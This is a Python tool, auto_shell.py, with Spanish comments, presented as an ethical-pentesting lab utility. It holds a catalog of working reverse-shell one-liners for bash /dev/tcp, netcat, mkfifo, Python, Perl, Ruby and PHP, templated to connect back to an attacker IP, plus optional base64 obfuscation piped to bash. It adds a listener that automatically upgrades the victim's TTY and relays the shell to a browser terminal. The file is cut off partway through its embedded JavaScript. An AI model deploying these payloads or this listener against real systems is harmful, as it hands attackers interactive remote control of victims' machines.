#!/usr/bin/env python3
"""
auto_shell.py — Automatizador de listener + mejora de TTY + GUI Web Terminal
para laboratorio de pentesting ético.

USO:
    python3 auto_shell.py --ip <IP> --port <PUERTO> [--encode] [--payload <NOMBRE>]
                          [--page-terminal / -pt] [--web-port <PUERTO_WEB>]

ADVERTENCIA:
    Uso exclusivo en entornos controlados y con autorización explícita.
"""

import argparse, base64, fcntl, hashlib, html, json, os, pty, select, shutil
import signal, socket, struct, subprocess, sys, termios, textwrap
import threading, time
from http.server import BaseHTTPRequestHandler, HTTPServer
from socketserver import ThreadingMixIn

class ThreadingHTTPServer(ThreadingMixIn, HTTPServer):
    """HTTPServer con un hilo por conexión — imprescindible para múltiples
    WebSockets simultáneos (Local PTY + Reverse Shell + peticiones HTTP)."""
    daemon_threads = True
    allow_reuse_address = True

# ═════════════════════════════════════════════════════════════════════════════
#  ANSI Colors
# ═════════════════════════════════════════════════════════════════════════════
class C:
    RESET = "\033[0m"; BOLD = "\033[1m"; RED = "\033[91m"; GREEN = "\033[92m"
    YELLOW = "\033[93m"; CYAN = "\033[96m"; WHITE = "\033[97m"; DIM = "\033[2m"
    MAGENTA = "\033[95m"

BANNER = rf"""
{C.CYAN}{C.BOLD}
  █████╗ ██╗   ██╗████████╗ ██████╗     ███████╗██╗  ██╗███████╗██╗     ██╗
 ██╔══██╗██║   ██║╚══██╔══╝██╔═══██╗    ██╔════╝██║  ██║██╔════╝██║     ██║
 ███████║██║   ██║   ██║   ██║   ██║    ███████╗███████║█████╗  ██║     ██║
 ██╔══██║██║   ██║   ██║   ██║   ██║    ╚════██║██╔══██║██╔══╝  ██║     ██║
 ██║  ██║╚██████╔╝   ██║   ╚██████╔╝    ███████║██║  ██║███████╗███████╗███████╗
 ╚═╝  ╚═╝ ╚═════╝    ╚═╝    ╚═════╝     ╚══════╝╚═╝  ╚═╝╚══════╝╚══════╝╚══════╝
{C.RESET}{C.DIM}  TTY Upgrade Automation + Web GUI — Pentesting Ético v3.1{C.RESET}
"""

# ═════════════════════════════════════════════════════════════════════════════
#  Payload catalog
# ═════════════════════════════════════════════════════════════════════════════
PAYLOAD_CATALOG: dict[str, tuple[str, str]] = {
    "python3": ("Python 3 (socket+subprocess)",
        "python3 -c 'import socket,subprocess,os;"
        "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
        "s.connect((\"{ip}\",{port}));"
        "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
        "subprocess.call([\"/bin/bash\",\"-i\"])'"),
    "bash":     ("Bash /dev/tcp",    "bash -i >& /dev/tcp/{ip}/{port} 0>&1"),
    "bash_196": ("Bash variante 196","0<&196;exec 196<>/dev/tcp/{ip}/{port}; sh <&196 >&196 2>&196"),
    "nc_e":     ("Netcat con -e",    "nc -e /bin/bash {ip} {port}"),
    "nc_mkfifo":("Netcat mkfifo",    "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc {ip} {port} >/tmp/f"),
    "perl":     ("Perl",
        "perl -e 'use Socket;$i=\"{ip}\";$p={port};"
        "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
        "connect(S,sockaddr_in($p,inet_aton($i)));"
        "open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/bash -i\");'"),
    "ruby":     ("Ruby",
        "ruby -rsocket -e 'f=TCPSocket.open(\"{ip}\",{port}).to_i;"
        "exec sprintf(\"/bin/bash -i <&%d >&%d 2>&%d\",f,f,f)'"),
    "php":      ("PHP proc_open",
        "php -r '$sock=fsockopen(\"{ip}\",{port});$proc=proc_open(\"/bin/bash -i\","
        "[0=>$sock,1=>$sock,2=>$sock],$pipes);'"),
}

# ═════════════════════════════════════════════════════════════════════════════
#  Terminal utilities
# ═════════════════════════════════════════════════════════════════════════════
def get_terminal_size() -> tuple[int, int]:
    try:
        packed = fcntl.ioctl(sys.stdout.fileno(), termios.TIOCGWINSZ, b"\x00"*8)
        r, c, _, _ = struct.unpack("HHHH", packed)
        if r > 0 and c > 0: return r, c
    except Exception: pass
    try:
        sz = os.get_terminal_size(); return sz.lines, sz.columns
    except Exception: pass
    return 24, 80

def check_dep(tool: str, fatal=True) -> str | None:
    p = shutil.which(tool)
    if p is None and fatal:
        print(f"{C.RED}[!] '{tool}' no encontrado.{C.RESET}"); sys.exit(1)
    return p

def copy_to_clipboard(text: str) -> bool:
    for tool, args in [("xclip",["-selection","clipboard"]),("xsel",["--clipboard","--input"]),("pbcopy",[])]:
        if shutil.which(tool):
            try:
                p = subprocess.Popen([tool]+args, stdin=subprocess.PIPE,
                                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                p.communicate(input=text.encode()); return True
            except Exception: continue
    return False

def sep(w=70): return f"{C.DIM}{'─'*w}{C.RESET}"

# ═════════════════════════════════════════════════════════════════════════════
#  Argparse
# ═════════════════════════════════════════════════════════════════════════════
def parse_args():
    keys = ", ".join(PAYLOAD_CATALOG)
    p = argparse.ArgumentParser(prog="auto_shell.py",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description="Automatiza listener + mejora TTY + GUI web. Solo para laboratorio propio.",
        epilog=textwrap.dedent(f"""\
            Ejemplos:
              python3 auto_shell.py --ip 192.168.1.10 --port 4444
              python3 auto_shell.py --ip 192.168.1.10 --port 4444 --encode
              python3 auto_shell.py --ip 192.168.1.10 --port 4444 -pt
              python3 auto_shell.py --ip 192.168.1.10 --port 4444 -pt --web-port 8080 -p bash -ec
            Payloads: {keys}"""))
    p.add_argument("--ip",       required=True,  metavar="IP")
    p.add_argument("--port",     required=True,  type=int, metavar="PUERTO")
    p.add_argument("--encode","-ec", action="store_true")
    p.add_argument("--payload","-p", metavar="NOMBRE", default=None)
    p.add_argument("--page-terminal","-pt", action="store_true")
    p.add_argument("--web-port", type=int, default=7777, metavar="PUERTO_WEB")
    p.add_argument("--no-auto-tty", action="store_true")
    p.add_argument("--no-color",    action="store_true")
    return p.parse_args()

# ═════════════════════════════════════════════════════════════════════════════
#  Validaciones
# ═════════════════════════════════════════════════════════════════════════════
def validate_ip(ip):
    parts = ip.split(".")
    if len(parts)!=4 or not all(x.isdigit() and 0<=int(x)<=255 for x in parts):
        print(f"{C.RED}[!] IP inválida: '{ip}'{C.RESET}"); sys.exit(1)

def validate_port(port):
    if not (1<=port<=65535):
        print(f"{C.RED}[!] Puerto inválido: {port}{C.RESET}"); sys.exit(1)

# ═════════════════════════════════════════════════════════════════════════════
#  Payload helpers
# ═════════════════════════════════════════════════════════════════════════════
def build_raw(key, ip, port):
    _, tmpl = PAYLOAD_CATALOG[key]
    return tmpl.format(ip=ip, port=port)

def encode_payload(raw):
    b64 = base64.b64encode(raw.encode()).decode()
    return f"echo {b64} | base64 -d | bash"

def interactive_selector(ip, port, encode):
    keys = list(PAYLOAD_CATALOG)
    print(f"\n{C.YELLOW}{C.BOLD}[*] Selecciona payload:{C.RESET}\n")
    for i, k in enumerate(keys, 1):
        print(f"  {C.CYAN}[{i}]{C.RESET} {C.WHITE}{PAYLOAD_CATALOG[k][0]}{C.RESET}  {C.DIM}({k}){C.RESET}")
    print()
    while True:
        try:
            ch = input(f"  {C.BOLD}Número [1-{len(keys)}]: {C.RESET}").strip()
            if ch.isdigit() and 1<=int(ch)<=len(keys):
                key = keys[int(ch)-1]; break
            print(f"  {C.RED}Inválido.{C.RESET}")
        except (KeyboardInterrupt, EOFError):
            print(f"\n{C.YELLOW}[*] Cancelado.{C.RESET}"); sys.exit(0)
    raw   = build_raw(key, ip, port)
    final = encode_payload(raw) if encode else raw
    return key, final

def display_payload(key, raw, final, encode):
    name, _ = PAYLOAD_CATALOG[key]
    print(f"\n{sep()}")
    print(f"{C.GREEN}{C.BOLD}[+] Payload: {name}{C.RESET}\n")
    if encode:
        print(f"  {C.DIM}Original:{C.RESET}\n  {C.DIM}{raw}{C.RESET}\n")
        print(f"  {C.CYAN}Base64:{C.RESET}\n  {C.WHITE}{C.BOLD}{final}{C.RESET}\n")
    else:
        print(f"  {C.CYAN}Payload:{C.RESET}\n  {C.WHITE}{C.BOLD}{final}{C.RESET}\n")
    if copy_to_clipboard(final):
        print(f"  {C.GREEN}✓ Copiado al portapapeles.{C.RESET}")
    else:
        print(f"  {C.DIM}  (xclip/xsel no disponibles — copia manualmente){C.RESET}")
    print(f"{sep()}\n")

# ═════════════════════════════════════════════════════════════════════════════
#  TTY manual instructions
# ═════════════════════════════════════════════════════════════════════════════
def show_tty_instructions(rows, cols):
    print(f"\n{C.YELLOW}{C.BOLD}[*] Pasos TTY manuales:{C.RESET}\n")
    steps = [("1. Shell remota","script /dev/null -c bash"),
             ("2. Suspende","Ctrl+Z"),("3. Local","stty raw -echo; fg"),
             ("4. Remota","reset xterm"),("5. Remota","export TERM=xterm\nexport SHELL=/bin/bash"),
             (f"6. Remota ({rows}×{cols})",f"stty rows {rows} columns {cols}")]
    for t, c in steps:
        print(f"  {C.GREEN}▶ {t}{C.RESET}")
        for l in c.split("\n"): print(f"    {C.WHITE}{l}{C.RESET}")
        print()

# ═════════════════════════════════════════════════════════════════════════════
#  CLI listener (sin GUI) — proxy stdin/stdout
# ═════════════════════════════════════════════════════════════════════════════
_server_sock: socket.socket | None = None

def _global_signal(sig, frame):
    print(f"\n{C.RED}[!] Interrupción. Cerrando...{C.RESET}")
    if _server_sock:
        try: _server_sock.close()
        except: pass
    print(f"{C.YELLOW}[*] Saliendo.{C.RESET}"); sys.exit(0)

def _restore_tty(old):
    try: termios.tcsetattr(sys.stdin.fileno(), termios.TCSADRAIN, old)
    except: pass

def _fwd_sock_stdout(sock, ev):
    try:
        while not ev.is_set():
            d = sock.recv(4096)
            if not d: break
            sys.stdout.buffer.write(d); sys.stdout.buffer.flush()
    finally: ev.set()

def _fwd_stdin_sock(sock, ev):
    try:
        while not ev.is_set():
            d = os.read(sys.stdin.fileno(), 1)
            if not d: break
            sock.sendall(d)
    finally: ev.set()

def _send_cmd(sock, cmd, delay=0.4):
    sock.sendall((cmd+"\n").encode()); time.sleep(delay)

def launch_listener_auto(port, rows, cols):
    """Listener CLI: acepta una reverse shell y hace proxy con stdin/stdout."""
    global _server_sock
    _server_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    _server_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try: _server_sock.bind(("0.0.0.0", port))
    except OSError as e:
        print(f"{C.RED}[!] Puerto {port}: {e}{C.RESET}"); sys.exit(1)
    _server_sock.listen(1)
    print(f"{C.GREEN}[+] Listener en 0.0.0.0:{port} — esperando...{C.RESET}")
    try: conn, addr = _server_sock.accept()
    except OSError: sys.exit(0)
    print(f"{C.GREEN}[+] Conexión de {addr[0]}:{addr[1]}{C.RESET}")
    time.sleep(0.5)
    _send_cmd(conn, "script /dev/null -c bash", 1.0)
    fd = sys.stdin.fileno()
    try: old = termios.tcgetattr(fd)
    except: old = None
    if old:
        try:
            raw = termios.tcgetattr(fd)
            raw[3] &= ~(termios.ECHO|termios.ICANON|termios.ISIG|termios.IEXTEN)
            raw[0] &= ~(termios.IXON|termios.ICRNL|termios.BRKINT|termios.INPCK|termios.ISTRIP)
            raw[1] &= ~termios.OPOST
            raw[6][termios.VMIN]=1; raw[6][termios.VTIME]=0
            termios.tcsetattr(fd, termios.TCSAFLUSH, raw)
        except: pass
    _send_cmd(conn, "reset xterm", 1.2)
    _send_cmd(conn, "export TERM=xterm", 0.3)
    _send_cmd(conn, "export SHELL=/bin/bash", 0.3)
    _send_cmd(conn, f"stty rows {rows} columns {cols}", 0.3)
    print(f"\r{C.GREEN}[+] TTY mejorada. Shell lista.{C.RESET}                ")
    ev = threading.Event()
    threading.Thread(target=_fwd_sock_stdout, args=(conn, ev), daemon=True).start()
    threading.Thread(target=_fwd_stdin_sock,  args=(conn, ev), daemon=True).start()
    ev.wait()
    if old: _restore_tty(old)
    print(f"\n{C.YELLOW}[*] Sesión cerrada.{C.RESET}")
    conn.close(); _server_sock.close()

def launch_listener_nc(port, nc_path):
    cmd = [nc_path, "-lvnp", str(port)]
    print(f"{C.GREEN}[+] {' '.join(cmd)}{C.RESET}")
    try:
        proc = subprocess.Popen(cmd, stdin=sys.stdin, stdout=sys.stdout, stderr=sys.stderr)
        proc.wait()
    except FileNotFoundError:
        print(f"{C.RED}[!] nc no encontrado.{C.RESET}"); sys.exit(1)

def countdown(secs, msg):
    for i in range(secs, 0, -1):
        print(f"\r{C.YELLOW}{msg} {i}s...{C.RESET}", end="", flush=True); time.sleep(1)
    print(f"\r{' '*60}\r", end="", flush=True)

# ═════════════════════════════════════════════════════════════════════════════
#  WebSocket RFC 6455 — handshake y framing (stdlib puro)
# ═════════════════════════════════════════════════════════════════════════════
WS_MAGIC = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

def _ws_handshake(conn: socket.socket, request: bytes) -> bool:
    lines = request.decode(errors="replace").split("\r\n")
    headers = {}
    for line in lines[1:]:
        if ": " in line:
            k, v = line.split(": ", 1)
            headers[k.lower()] = v.strip()
    key = headers.get("sec-websocket-key", "")
    if not key: return False
    accept = base64.b64encode(hashlib.sha1((key+WS_MAGIC).encode()).digest()).decode()
    resp = ("HTTP/1.1 101 Switching Protocols\r\n"
            "Upgrade: websocket\r\nConnection: Upgrade\r\n"
            f"Sec-WebSocket-Accept: {accept}\r\n\r\n")
    conn.sendall(resp.encode()); return True

def _ws_recv_frame(conn: socket.socket) -> bytes | None:
    try:
        h = _recvexact(conn, 2)
        if h is None: return None
        opcode = h[0] & 0x0F
        if opcode == 8: return None  # CLOSE
        length = h[1] & 0x7F
        if length == 126:
            ext = _recvexact(conn, 2)
            if ext is None: return None
            length = struct.unpack("!H", ext)[0]
        elif length == 127:
            ext = _recvexact(conn, 8)
            if ext is None: return None
            length = struct.unpack("!Q", ext)[0]
        masked = bool(h[1] & 0x80)
        mask   = _recvexact(conn, 4) if masked else b"\x00"*4
        if mask is None: return None
        data = _recvexact(conn, length)
        if data is None: return None
        if masked:
            data = bytes(b ^ mask[i%4] for i, b in enumerate(data))
        return data
    except Exception: return None

def _ws_send_frame(conn: socket.socket, data: bytes) -> bool:
    try:
        length = len(data)
        if length < 126:        header = bytes([0x81, length])
        elif length < 65536:    header = struct.pack("!BBH", 0x81, 126, length)
        else:                   header = struct.pack("!BBQ", 0x81, 127, length)
        conn.sendall(header + data); return True
    except Exception: return False

def _recvexact(conn: socket.socket, n: int) -> bytes | None:
    buf = b""
    while len(buf) < n:
        try:
            chunk = conn.recv(n - len(buf))
            if not chunk: return None
            buf += chunk
        except Exception: return None
    return buf

# ═════════════════════════════════════════════════════════════════════════════
#  PTY session (pestaña Local de la GUI)
# ═════════════════════════════════════════════════════════════════════════════
class PtySession:
    """Bash PTY local para la pestaña 'Local' de la GUI."""
    def __init__(self, cols=220, rows=50):
        self.cols = cols; self.rows = rows
        self.master_fd: int | None = None
        self.pid: int | None = None
        self.alive = False

    def start(self):
        # Usamos os.openpty() + subprocess.Popen en lugar de pty.fork().
        # pty.fork() no es seguro con hilos activos (ThreadingHTTPServer).
        master_fd, slave_fd = os.openpty()
        try:
            winsize = struct.pack("HHHH", self.rows, self.cols, 0, 0)
            fcntl.ioctl(master_fd, termios.TIOCSWINSZ, winsize)
        except: pass
        env = os.environ.copy()
        env["TERM"] = "xterm-256color"
        env["SHELL"] = "/bin/bash"

        # CRÍTICO: bash necesita un terminal controlador (controlling tty).
        # Sin TIOCSCTTY bash recibe SIGHUP al primer acceso al tty y muere.
        # La secuencia correcta en el hijo es:
        #   1. os.setsid()      → nueva sesión sin ctty
        #   2. TIOCSCTTY        → asignar slave como ctty de esta sesión
        _slave_fd = slave_fd   # capturar para el closure
        def _setup_child():
            os.setsid()
            fcntl.ioctl(_slave_fd, termios.TIOCSCTTY, 0)

        proc = subprocess.Popen(
            ["/bin/bash", "--login"],
            stdin=slave_fd, stdout=slave_fd, stderr=slave_fd,
            close_fds=True, env=env,
            preexec_fn=_setup_child,
        )
        os.close(slave_fd)     # padre no necesita el extremo esclavo
        self.pid = proc.pid
        self.master_fd = master_fd
        self.alive = True
        self._proc = proc

    def resize(self, cols, rows):
        self.cols = cols; self.rows = rows
        if self.master_fd is not None:
            try:
                winsize = struct.pack("HHHH", rows, cols, 0, 0)
                fcntl.ioctl(self.master_fd, termios.TIOCSWINSZ, winsize)
            except: pass

    def write(self, data: bytes):
        if self.master_fd and self.alive:
            try: os.write(self.master_fd, data)
            except OSError: self.alive = False

    def read(self, size=4096) -> bytes | None:
        """
        Returns:
          bytes  — data available
          b""    — no data right now (select timeout), caller should loop
          None   — process died / fd closed, caller should exit
        """
        fd = self.master_fd          # local copy — avoids race if close() runs concurrently
        if fd is None or not self.alive: return None
        try:
            r, _, _ = select.select([fd], [], [], 0.05)
            if r:
                data = os.read(fd, size)
                if not data:         # EOF — process exited
                    self.alive = False
                    return None
                return data
            return b""               # select timeout — no data, still alive
        except (OSError, ValueError):
            self.alive = False
            return None

    def close(self):
        self.alive = False
        if hasattr(self, '_proc') and self._proc:
            try: self._proc.terminate()
            except: pass
        elif self.pid:
            try: os.kill(self.pid, signal.SIGTERM)
            except: pass
        if self.master_fd:
            try: os.close(self.master_fd)
            except: pass
        self.master_fd = None

# ═════════════════════════════════════════════════════════════════════════════
#  ReverseShellSession — gestiona la reverse shell de la víctima en la GUI
#
#  Cuando la víctima conecta al puerto TCP, este objeto:
#    1. Aplica el auto-upgrade de TTY sobre el socket raw.
#    2. Sirve de bridge entre ese socket y cualquier cliente WebSocket
#       que se conecte a /ws/shell.
#    3. Notifica a todos los WS activos cuando hay nueva salida.
# ═════════════════════════════════════════════════════════════════════════════
class ReverseShellSession:
    def __init__(self):
        self.sock: socket.socket | None = None   # socket de la víctima
        self.addr: tuple | None = None
        self.alive = False
        self.lock  = threading.Lock()
        # Clientes WebSocket suscritos (ws_conn: socket)
        self._ws_clients: list[socket.socket] = []
        # Evento que se dispara cuando llega la víctima
        self.connected_event = threading.Event()

    # ── Registro de clientes WS ───────────────────────────────────────────────
    def add_ws_client(self, ws_conn: socket.socket):
        with self.lock:
            self._ws_clients.append(ws_conn)
            _dbg(f"add_ws_client: nuevo cliente, total={len(self._ws_clients)}, alive={self.alive}")
            if self.alive and self.addr:
                _dbg(f"add_ws_client: shell ya activa → enviando shell_connected inmediatamente")
                ok = _ws_send_frame(ws_conn, json.dumps({
                    "type": "shell_connected",
                    "msg":  f"✓ Shell ya activa desde {self.addr[0]}:{self.addr[1]}"
                }).encode())
                _dbg(f"add_ws_client: ws_send_frame resultado={ok}")

    def remove_ws_client(self, ws_conn: socket.socket):
        with self.lock:
            self._ws_clients = [c for c in self._ws_clients if c is not ws_conn]

    def _broadcast_nolock(self, msg: dict):
        """Broadcast sin tomar el lock — llamar solo cuando ya se tiene el lock."""
        data = json.dumps(msg).encode()
        dead = []
        _dbg(f"_broadcast_nolock: type={msg.get('type')} a {len(self._ws_clients)} clientes")
        for c in self._ws_clients:
            ok = _ws_send_frame(c, data)
            _dbg(f"  → send a {id(c)}: {'OK' if ok else 'FAIL (cliente muerto)'}")
            if not ok:
                dead.append(c)
        for c in dead:
            self._ws_clients = [x for x in self._ws_clients if x is not c]
        if dead:
            _dbg(f"  purgados {len(dead)} clientes muertos")

    def broadcast(self, msg: dict):
        """Envía un mensaje JSON a todos los clientes WS registrados."""
        with self.lock:
            self._broadcast_nolock(msg)

    # ── Lanzar el servidor TCP y esperar a la víctima ─────────────────────────
    def start_listener(self, port: int, rows: int, cols: int):
        """Corre en hilo propio. Acepta la conexión, hace TTY upgrade y enruta."""
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            srv.bind(("0.0.0.0", port))
        except OSError as e:
            print(f"{C.RED}[!] Puerto {port} ocupado: {e}{C.RESET}")
            return
        srv.listen(1)
        # El mensaje de inicio lo imprime main() para evitar duplicados

        while True:                         # re-escucha tras cada sesión
            try:
                conn, addr = srv.accept()
            except OSError:
                break
            print(f"{C.GREEN}[+] Reverse shell recibida de {addr[0]}:{addr[1]}{C.RESET}")
            _dbg(f"TCP: conexión aceptada de {addr[0]}:{addr[1]}")
            self.sock  = conn
            self.addr  = addr
            self.connected_event.set()

            # Fijar alive=True y notificar a WS existentes de forma ATÓMICA
            with self.lock:
                self.alive = True
                n_clients = len(self._ws_clients)
                _dbg(f"TCP: alive=True, WS clients registrados en este momento: {n_clients}")
                self._broadcast_nolock({"type": "shell_connected",
                                        "msg":  f"✓ Reverse shell conectada desde {addr[0]}:{addr[1]}"})
                _dbg(f"TCP: broadcast shell_connected enviado a {n_clients} clientes")

            # Auto-upgrade TTY sobre el socket raw
            time.sleep(0.5)
            self._upgrade_tty(conn, rows, cols)

            # Bombear salida del socket a todos los WS
            self._pump_output(conn)

            # Limpiar tras la desconexión
            self.alive = False
            self.connected_event.clear()
            try: conn.close()
            except: pass
            print(f"{C.YELLOW}[*] Reverse shell cerrada. Esperando nueva conexión...{C.RESET}")
            self.broadcast({"type": "shell_disconnected",
                            "msg":  "Reverse shell desconectada. Esperando nueva conexión..."})

        srv.close()

    def _upgrade_tty(self, conn: socket.socket, rows: int, cols: int):
        """Envía los comandos de mejora de TTY al socket de la víctima."""
        def s(cmd, delay=0.4):
            try: conn.sendall((cmd+"\n").encode())
            except: pass
            time.sleep(delay)
        s("script /dev/null -c bash", 1.0)
        s("reset xterm", 1.2)
        s("export TERM=xterm-256color", 0.3)
        s("export SHELL=/bin/bash", 0.3)
        s(f"stty rows {rows} columns {cols}", 0.3)
        print(f"{C.GREEN}[+] TTY upgrade enviado a la víctima.{C.RESET}")
        self.broadcast({"type": "output",
                        "data": f"\r\n\x1b[32m[✓] TTY mejorada — {rows}×{cols}\x1b[0m\r\n"})

    def _pump_output(self, conn: socket.socket):
        """Lee del socket de la víctima y hace broadcast a todos los WS."""
        conn.setblocking(False)
        while self.alive:
            try:
                r, _, _ = select.select([conn], [], [], 0.1)
                if r:
                    data = conn.recv(4096)
                    if not data:
                        break
                    self.broadcast({"type": "output",
                                    "data": data.decode(errors="replace")})
            except Exception:
                break
        self.alive = False

    def send_input(self, data: bytes):
        """Envía datos de teclado desde el WS al socket de la víctima."""
        if self.sock and self.alive:
            try: self.sock.sendall(data)
            except: self.alive = False

    def resize(self, cols: int, rows: int):
        """Envía stty resize a la víctima."""
        if self.sock and self.alive:
            try: self.sock.sendall(f"stty rows {rows} columns {cols}\n".encode())
            except: pass


# Instancia global de la sesión de reverse shell
_rev_session = ReverseShellSession()

# ── Debug logger ──────────────────────────────────────────────────────────────
import datetime as _dt

def _dbg(msg: str):
    """Imprime un mensaje de debug con timestamp y lo almacena para /api/debug."""
    ts = _dt.datetime.now().strftime("%H:%M:%S.%f")[:-3]
    line = f"[DBG {ts}] {msg}"
    print(line)
    _debug_log.append(line)
    if len(_debug_log) > 200:
        _debug_log.pop(0)

_debug_log: list[str] = []

# ═════════════════════════════════════════════════════════════════════════════
#  HTML de la GUI  (dos pestañas: Local PTY + Reverse Shell)
# ═════════════════════════════════════════════════════════════════════════════
# ── Static JS (served at /app.js, outside f-string to avoid escape issues) ──
_APP_JS = 'function ansiToHtml(raw) {\n  let out = raw.replace(/&/g,\'&amp;\').replace(/</g,\'&lt;\').replace(/>/g,\'&gt;\');\n  out = out.replace(/\\r\\n/g,\'\\n\').replace(/\\r/g,\'\\n\');\n  out = out.replace(/\\x1b\\][^\\x07\\x1b]*(?:\\x07|\\x1b\\\\)/g,\'\');\n  out = out.replace(/\\x1b\\[(?!\\d*;*m)[\\d;]*[A-HJKSThlsu]/g,\'\');\n  out = out.replace(/\\x1b\\[\\?[\\d]+[hl]/g,\'\');\n  out = out.replace(/\\x1b[^\\[]/g,\'\');\n  const FG={30:\'#1e2533\',31:\'#ff4757\',32:\'#3fb950\',33:\'#d29922\',34:\'#388bfd\',\n            35:\'#bd93f9\',36:\'#00d4aa\',37:\'#e6edf3\',90:\'#8b949e\',91:\'#ff6b81\',\n            92:\'#5ef08a\',93:\'#ffee77\',94:\'#45a7ff\',95:\'#d5a6f9\',96:\'#4aeac6\',97:\'#fff\'};\n  const BG={40:\'#1e2533\',41:\'#ff4757\',42:\'#3fb950\',43:\'#d29922\',\n            44:\'#388bfd\',45:\'#bd93f9\',46:\'#00d4aa\',47:\'#e6edf3\'};\n  let res=\'\',opens=0;\n  for (const part of out.split(/(\\x1b\\[[\\d;]*m)/)) {\n    if (part.startsWith(\'\\x1b[\') && part.endsWith(\'m\')) {\n      const codes=part.slice(2,-1).split(\';\').map(Number);\n      if(!codes[0]){while(opens-->0)res+=\'</span>\';opens=0;}\n      else{\n        let st=\'\';\n        for(const c of codes){\n          if(c===1)st+=\'font-weight:bold;\';\n          else if(c===2)st+=\'opacity:.6;\';\n          else if(c===3)st+=\'font-style:italic;\';\n          else if(c===4)st+=\'text-decoration:underline;\';\n          else if(FG[c])st+=`color:${FG[c]};`;\n          else if(BG[c])st+=`background:${BG[c]};`;\n        }\n        if(st){res+=`<span style="${st}">`;opens++;}\n      }\n    } else { res+=part; }\n  }\n  while(opens-->0)res+=\'</span>\';\n  return res;\n}\n\nfunction writeTerm(id,data){\n  const el=document.getElementById(id);if(!el)return;\n  const sp=document.createElement(\'span\');\n  sp.innerHTML=ansiToHtml(data).replace(/\\n/g,\'<br>\');\n  el.appendChild(sp);el.scrollTop=el.scrollHeight;\n}\n\nconst PAYLOADS=window.__AS.payloads,QCMDS=window.__AS.qcmds;\nconst WS_HOST=window.location.hostname,WS_PORT=window.location.port||\'80\';\nlet wsLocal=null,wsShell=null,reconnTL=null,reconnTS=null;\nlet activeTab=\'local\',shellLive=false,_exiting=false;\nlet histL=[],histS=[],hidxL={v:-1},hidxS={v:-1};\nlet _pendL=[],_pendS=[];\n\nfunction connectLocalWS(){\n  if(wsLocal){try{wsLocal.close()}catch(_){}wsLocal=null;}\n  wsLocal=new WebSocket(`ws://${WS_HOST}:${WS_PORT}/ws/terminal`);\n  wsLocal.onopen=()=>{\n    setDot(\'ok\',\'Local PTY activa\');addLog(\'Local PTY conectada\',\'ok\');\n    document.getElementById(\'ii-local\').textContent=\'Activa\';\n    notify(\'✓ Local PTY conectada\',\'ok\');\n    wsLocal.send(JSON.stringify({type:\'resize\',cols:termCols(\'out-local\'),rows:40}));\n    _pendL.forEach(d=>writeTerm(\'out-local\',d));_pendL=[];\n  };\n  wsLocal.onmessage=e=>{\n    try{const m=JSON.parse(e.data);\n      if(m.type===\'output\'){if(wsLocal&&wsLocal.readyState===1)writeTerm(\'out-local\',m.data);else _pendL.push(m.data);}\n    }catch(_){}\n  };\n  wsLocal.onclose=()=>{\n    document.getElementById(\'ii-local\').textContent=\'Cerrada\';\n    if(!_exiting){clearTimeout(reconnTL);reconnTL=setTimeout(connectLocalWS,3000);}\n  };\n  wsLocal.onerror=e=>{addLog(\'Error WS local\',\'err\');console.error(e);};\n}\n\nfunction connectShellWS(){\n  if(wsShell){try{wsShell.close()}catch(_){}wsShell=null;}\n  wsShell=new WebSocket(`ws://${WS_HOST}:${WS_PORT}/ws/shell`);\n  wsShell.onopen=()=>addLog(\'WS shell conectado ✓\',\'ok\');\n  wsShell.onmessage=e=>{\n    try{const m=JSON.parse(e.data);\n      if(m.type===\'output\'){if(shellLive)writeTerm(\'out-shell\',m.data);else _pendS.push(m.data);}\n      else if(m.type===\'shell_connected\')onShellConn(m.msg);\n      else if(m.type===\'shell_disconnected\')onShellDisc(m.msg);\n    }catch(_){}\n  };\n  wsShell.onclose=()=>{if(!_exiting){clearTimeout(reconnTS);reconnTS=setTimeout(connectShellWS,3000);}};\n  wsShell.onerror=e=>{addLog(\'Error WS shell\',\'err\');console.error(e);};\n}\n\nfunction onShellConn(msg){\n  shellLive=true;\n  document.getElementById(\'shell-waiting\').classList.add(\'hidden\');\n  document.getElementById(\'shell-input-row\').style.display=\'flex\';\n  document.getElementById(\'shell-tab\').className=\'t-tab live\';\n  document.getElementById(\'ii-shell\').textContent=\'Conectada ✓\';\n  _pendS.forEach(d=>writeTerm(\'out-shell\',d));_pendS=[];\n  addLog(msg||\'Reverse shell conectada\',\'ok\');\n  notify(\'🎯 ¡Reverse shell recibida!\',\'ok\');\n  setDot(\'ok\',\'Reverse shell activa\');\n  switchTermTab(\'shell\');\n}\n\nfunction onShellDisc(msg){\n  shellLive=false;\n  document.getElementById(\'shell-waiting\').classList.remove(\'hidden\');\n  document.getElementById(\'shell-input-row\').style.display=\'none\';\n  document.getElementById(\'shell-tab\').className=\'t-tab waiting\';\n  document.getElementById(\'ii-shell\').textContent=\'Esperando...\';\n  addLog(msg||\'Shell cerrada\',\'err\');notify(\'Shell desconectada\',\'err\');\n  if(activeTab===\'shell\')setDot(\'wait\',\'Esperando...\');\n}\n\nfunction termCols(id){const el=document.getElementById(id);return el?Math.floor(el.clientWidth/8)||200:200;}\n\nfunction setupInput(inpId,wsGetter,hist,hidx){\n  const inp=document.getElementById(inpId);if(!inp)return;\n  inp.addEventListener(\'keydown\',e=>{\n    const ws=wsGetter();\n    if(e.key===\'Enter\'){\n      e.preventDefault();const val=inp.value;\n      if(ws&&ws.readyState===1)ws.send(JSON.stringify({type:\'input\',data:val+\'\\n\'}));\n      if(val){hist.unshift(val);if(hist.length>100)hist.pop();}\n      hidx.v=-1;inp.value=\'\';\n    }else if(e.key===\'ArrowUp\'){\n      e.preventDefault();if(hidx.v<hist.length-1)hidx.v++;inp.value=hist[hidx.v]||\'\';\n    }else if(e.key===\'ArrowDown\'){\n      